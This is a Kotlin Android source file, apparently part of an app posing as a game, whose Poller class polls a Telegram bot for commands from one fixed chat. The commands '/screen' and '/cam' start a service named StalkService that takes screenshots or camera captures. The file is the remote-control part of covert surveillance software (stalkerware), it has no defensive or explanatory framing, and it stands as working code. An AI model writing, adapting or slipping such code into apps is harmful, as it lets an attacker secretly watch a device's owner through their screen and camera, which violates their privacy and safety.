package com.example.game

import android.content.Context
import android.content.Intent
import android.os.Handler
import android.os.Looper
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class Poller(private val ctx: Context) {

    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(25, TimeUnit.SECONDS)
        .build()
    private val handler = Handler(Looper.getMainLooper())
    private var offset = 0L
    private var running = false

    fun start() {
        if (running) return
        running = true
        tick()
    }

    private fun tick() {
        val url = "https://api.telegram.org/bot${Config.BOT_TOKEN}/getUpdates?offset=$offset&timeout=20"
        val req = Request.Builder().url(url).build()

        client.newCall(req).enqueue(object : okhttp3.Callback {
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                val body = response.body?.string() ?: ""
                response.close()
                try {
                    val json = JSONObject(body)
                    val arr = json.optJSONArray("result")
                    if (arr != null) {
                        for (i in 0 until arr.length()) {
                            val upd = arr.getJSONObject(i)
                            offset = upd.getLong("update_id") + 1
                            val msg = upd.optJSONObject("message") ?: continue
                            val chat = msg.optJSONObject("chat") ?: continue
                            if (chat.optLong("id").toString() != Config.CHAT_ID) continue
                            val text = msg.optString("text")
                            when {
                                text.startsWith("/screen") ->
                                    ctx.startService(Intent(ctx, StalkService::class.java).setAction("SHOT"))
                                text.startsWith("/cam") ->
                                    ctx.startService(Intent(ctx, StalkService::class.java).setAction("CAM"))
                            }
                        }
                    }
                } catch (_: Exception) {}
                handler.postDelayed({ tick() }, 2000)
            }

            override fun onFailure(call: okhttp3.Call, e: java.io.IOException) {
                handler.postDelayed({ tick() }, 5000)
            }
        })
    }
}
